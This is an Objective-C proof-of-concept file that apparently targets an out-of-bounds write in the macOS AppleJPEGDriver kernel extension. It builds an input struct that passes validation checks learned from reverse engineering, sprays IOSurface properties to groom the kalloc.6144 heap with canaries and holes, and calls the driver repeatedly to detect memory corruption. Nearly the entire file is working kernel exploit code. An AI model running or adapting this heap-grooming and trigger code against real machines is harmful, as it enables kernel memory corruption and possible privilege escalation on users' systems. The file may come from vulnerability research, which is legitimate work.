/*
 * v047_oob_targeted.m — Targeted OOB trigger using Ghidra RE validation bypass
 *
 * From decompilation of startEncoderExt, the input struct must satisfy:
 *   offset +0x1c: (val & 0xfffe) < 10    → use 0 or 2 or 4 or 6 or 8
 *   offset +0x04: val >= 0x100            → use 0x200 (512)
 *   offset +0x0c: val >= 7               → use 0x10 (16)
 *   offset +0x14: val >= 4 && val < 0x10000 → use 0x100 (256)
 *   offset +0x18: val >= 2 && val <= 0xffff → use 0x100 (256)
 *   offset +0x30: must be non-zero for code path entry
 *
 * With these set, the rest of the struct is processed by the driver,
 * reaching the allocation/copy code that causes the OOB.
 *
 * Build:
 *   clang -framework Foundation -framework IOKit -framework IOSurface \
 *         -framework CoreFoundation -O2 -fobjc-arc \
 *         -o v047_oob_targeted v047_oob_targeted.m
 */

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurface.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>

#define CANARY_BYTE 0x42
#define PROP_SIZE 5120
#define SPRAY_COUNT 100

static int logfd = -1;

static void logmsg(const char *fmt, ...) {
    char buf[512];
    va_list ap;
    va_start(ap, fmt);
    int len = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    printf("%s", buf);
    if (logfd >= 0) {
        write(logfd, buf, len);
        fcntl(logfd, F_FULLFSYNC);
    }
}

/* Build an input struct that passes all validation checks AND
 * avoids the massive-allocation NULL deref path.
 *
 * From Ghidra RE of startEncoderExt:
 *   +0x04: input size (>= 0x100)
 *   +0x0c: output quality (>= 7)
 *   +0x14: horizontal resolution (>= 4, < 0x10000)
 *   +0x18: vertical resolution (>= 2, <= 0xffff)
 *   +0x1c: subsample mode ((val & 0xfffe) < 10)
 *   +0x20: flags (bit 0 = ?, bit 3 = quantTable mode, bit 4 = ?)
 *   +0x2c: chroma subsampling type (used in getMCUInfo)
 *   +0x30: IOSurface port (non-zero = use IOSurface path)
 *   +0x48: codec index
 *   +0x54: slice height
 *   +0x58: slice mode flag
 *
 * Strategy: zero everything first, set only the required fields
 * to minimum valid values. Then randomize ONLY the fields that
 * don't control allocation size (offsets 0x5C and above). */
static void build_valid_input(uint8_t *buf, int variant) {
    /* Start with all zeros — safest baseline */
    memset(buf, 0, 4096);

    /* Required validation fields */
    *(uint32_t *)(buf + 0x04) = 0x200;      /* input size */
    *(uint32_t *)(buf + 0x0c) = 0x10;       /* quality */
    *(uint32_t *)(buf + 0x14) = 0x40;       /* horiz res (small) */
    *(uint32_t *)(buf + 0x18) = 0x40;       /* vert res (small) */
    *(uint32_t *)(buf + 0x1c) = 0x0;        /* subsample mode 0 */
    *(uint32_t *)(buf + 0x20) = 0x0;        /* flags = 0 */
    *(uint32_t *)(buf + 0x2c) = 0x0;        /* chroma = 0 (4:2:0) */
    *(uint64_t *)(buf + 0x30) = 0;          /* 0 = no IOSurface (simpler path) */
    *(uint32_t *)(buf + 0x48) = 0;          /* codec 0 */
    *(uint32_t *)(buf + 0x54) = 0;          /* no slicing */
    *(uint32_t *)(buf + 0x58) = 0;          /* no slice mode */

    /* Vary specific fields per variant to explore different code paths */
    switch (variant % 8) {
        case 0: /* baseline: all minimum values */
            break;
        case 1: /* try with IOSurface path (non-zero +0x30) */
            *(uint64_t *)(buf + 0x30) = 1;
            break;
        case 2: /* different subsample mode */
            *(uint32_t *)(buf + 0x1c) = 2;
            break;
        case 3: /* larger resolution */
            *(uint32_t *)(buf + 0x14) = 0x200;
            *(uint32_t *)(buf + 0x18) = 0x200;
            break;
        case 4: /* with slicing */
            *(uint32_t *)(buf + 0x54) = 0x10;
            *(uint32_t *)(buf + 0x58) = 1;
            break;
        case 5: /* quant table flag */
            *(uint32_t *)(buf + 0x20) = 0x8;
            *(uint64_t *)(buf + 0x30) = 1;
            break;
        case 6: /* chroma 4:2:2 + IOSurface */
            *(uint32_t *)(buf + 0x2c) = 1;
            *(uint64_t *)(buf + 0x30) = 1;
            break;
        case 7: /* larger input + quality */
            *(uint32_t *)(buf + 0x04) = 0x1000;
            *(uint32_t *)(buf + 0x0c) = 0x64;
            *(uint64_t *)(buf + 0x30) = 1;
            break;
    }

    /* Stamp data region with CORRUPT! (offsets 0x5C+) */
    for (int j = 0x5C; j < 4096 - 7; j += 8)
        memcpy(buf + j, "CORRUPT!", 8);
}

int main() {
    logfd = open("/Users/dmaynor/v047-oob-targeted.log",
                 O_WRONLY | O_CREAT | O_TRUNC, 0644);

    logmsg("=== V-047 Targeted OOB (Ghidra-guided validation bypass) ===\n");
    logmsg("PID=%d UID=%d\n\n", getpid(), getuid());

    /* Phase 1: IOSurface canary spray */
    logmsg("[Phase 1] IOSurface canary spray...\n");

    NSDictionary *surfProps = @{
        (id)kIOSurfaceWidth: @64,
        (id)kIOSurfaceHeight: @64,
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @0x42475241,
    };

    /* Exhaust spray */
    #define NUM_EXHAUST 20
    #define EXHAUST_PER 200
    IOSurfaceRef exhaust_surfs[NUM_EXHAUST];
    uint8_t *filler = malloc(PROP_SIZE);
    memset(filler, 0xAA, PROP_SIZE);

    for (int s = 0; s < NUM_EXHAUST; s++) {
        exhaust_surfs[s] = IOSurfaceCreate((__bridge CFDictionaryRef)surfProps);
        for (int p = 0; p < EXHAUST_PER; p++) {
            *(uint32_t *)filler = (s << 16) | p;
            NSString *key = [NSString stringWithFormat:@"ex_%d_%d", s, p];
            NSData *val = [NSData dataWithBytes:filler length:PROP_SIZE];
            IOSurfaceSetValue(exhaust_surfs[s], (__bridge CFStringRef)key,
                              (__bridge CFTypeRef)val);
        }
    }
    logmsg("[+] %d exhaust allocs in kalloc.6144\n", NUM_EXHAUST * EXHAUST_PER);

    /* Canary surface */
    IOSurfaceRef target = IOSurfaceCreate((__bridge CFDictionaryRef)surfProps);
    uint8_t *canary = malloc(PROP_SIZE);

    for (int i = 0; i < SPRAY_COUNT; i++) {
        memset(canary, CANARY_BYTE, PROP_SIZE);
        *(uint32_t *)canary = i;
        *(uint32_t *)(canary + 4) = 0xDEADBEEF;
        NSString *key = [NSString stringWithFormat:@"canary_%d", i];
        NSData *val = [NSData dataWithBytes:canary length:PROP_SIZE];
        IOSurfaceSetValue(target, (__bridge CFStringRef)key,
                          (__bridge CFTypeRef)val);
    }
    for (int i = 0; i < SPRAY_COUNT; i += 2) {
        NSString *key = [NSString stringWithFormat:@"canary_%d", i];
        IOSurfaceRemoveValue(target, (__bridge CFStringRef)key);
    }
    logmsg("[+] %d canaries, 50 holes\n\n", SPRAY_COUNT);

    /* Phase 2: Targeted OOB attempts */
    logmsg("[Phase 2] Targeted OOB with validated struct...\n");

    io_service_t svc = IOServiceGetMatchingService(
        kIOMasterPortDefault, IOServiceMatching("AppleJPEGDriver"));
    if (!svc) { logmsg("[FAIL] service not found\n"); return 1; }

    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) { logmsg("[FAIL] open: 0x%x\n", kr); return 1; }
    logmsg("[+] AppleJPEGDriver opened\n");

    uint8_t input[4096];
    uint8_t output[4096];
    int corruption_found = 0;

    for (int attempt = 0; attempt < 500 && !corruption_found; attempt++) {
        build_valid_input(input, attempt);

        /* Log */
        {
            char line[128];
            int len = snprintf(line, sizeof(line),
                "attempt=%d off4=0x%x off14=0x%x off18=0x%x off1c=0x%x off30=0x%llx\n",
                attempt,
                *(uint32_t *)(input + 0x04),
                *(uint32_t *)(input + 0x14),
                *(uint32_t *)(input + 0x18),
                *(uint32_t *)(input + 0x1c),
                *(uint64_t *)(input + 0x30));
            if (logfd >= 0) { write(logfd, line, len); fcntl(logfd, F_FULLFSYNC); }
        }

        size_t outsz = sizeof(output);
        kr = IOConnectCallStructMethod(conn, 5, input, sizeof(input),
                                       output, &outsz);

        if (attempt < 10 || attempt % 50 == 0)
            logmsg("  attempt %d: 0x%08x%s\n", attempt, kr,
                   kr == 0 ? " *** SUCCESS" : "");

        /* Check canaries */
        for (int i = 1; i < SPRAY_COUNT && !corruption_found; i += 2) {
            NSString *key = [NSString stringWithFormat:@"canary_%d", i];
            CFTypeRef val = IOSurfaceCopyValue(target, (__bridge CFStringRef)key);
            if (!val) continue;

            if (CFGetTypeID(val) == CFDataGetTypeID()) {
                const uint8_t *bytes = CFDataGetBytePtr((CFDataRef)val);
                CFIndex len = CFDataGetLength((CFDataRef)val);

                if (len >= 8) {
                    uint32_t magic = *(uint32_t *)(bytes + 4);
                    if (magic != 0xDEADBEEF) {
                        logmsg("\n!!! CORRUPTION DETECTED !!!\n");
                        logmsg("  Canary %d: magic=0x%08x\n", i, magic);
                        logmsg("  Attempt: %d, kr=0x%08x\n", attempt, kr);
                        logmsg("  First 64 bytes: ");
                        for (int b = 0; b < 64 && b < len; b++)
                            logmsg("%02x", bytes[b]);
                        logmsg("\n");
                        for (int b = 0; b < len - 7; b++) {
                            if (memcmp(bytes + b, "CORRUPT!", 8) == 0) {
                                logmsg("  >>> 'CORRUPT!' AT OFFSET %d <<<\n", b);
                                break;
                            }
                        }
                        corruption_found = 1;
                        int evfd = open("/Users/dmaynor/v047-oob-evidence.bin",
                                        O_WRONLY | O_CREAT | O_TRUNC, 0644);
                        if (evfd >= 0) { write(evfd, bytes, len); close(evfd); }
                    }

                    if (!corruption_found) {
                        for (int b = 8; b < len; b++) {
                            if (bytes[b] != CANARY_BYTE) {
                                logmsg("\n!!! CANARY BYTE CORRUPT offset %d: 0x%02x !!!\n",
                                       b, bytes[b]);
                                logmsg("  Attempt: %d\n", attempt);
                                corruption_found = 1;
                                int evfd = open("/Users/dmaynor/v047-oob-evidence.bin",
                                                O_WRONLY | O_CREAT | O_TRUNC, 0644);
                                if (evfd >= 0) { write(evfd, bytes, len); close(evfd); }
                                break;
                            }
                        }
                    }
                }
            }
            CFRelease(val);
        }
    }

    if (!corruption_found)
        logmsg("\n[*] 500 attempts, no corruption detected.\n");

    IOServiceClose(conn);
    CFRelease(target);
    for (int s = 0; s < NUM_EXHAUST; s++)
        if (exhaust_surfs[s]) CFRelease(exhaust_surfs[s]);
    close(logfd);
    free(filler);
    free(canary);
    return corruption_found ? 0 : 1;
}
